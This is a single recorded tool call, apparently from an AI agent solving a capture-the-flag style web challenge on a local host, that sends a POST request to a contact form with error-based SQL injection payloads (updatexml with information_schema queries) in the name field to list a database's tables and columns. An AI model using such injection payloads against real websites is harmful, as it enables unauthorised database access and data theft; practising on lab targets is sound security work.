# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"报错注入枚举 challenge 库表名与列名","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"email":"alice@example.com","fullname":"{{params(p)}}","message":"test message","phone":"1234567890","subject":"Hello","submit":""},"fuzztag":true,"max-body-size":800,"method":"POST","regexp-match":"XPATH syntax error: '[^']*'","timeout":20,"url":"http://127.0.0.1:32979/send.php","variables":{"p":["Alice' AND updatexml(1,concat(0x7e,(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema='challenge')),1)-- -","Alice' AND updatexml(1,concat(0x7e,(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_schema='challenge')),1)-- -"]}},"identifier":"sqli_dump_tables"}
```

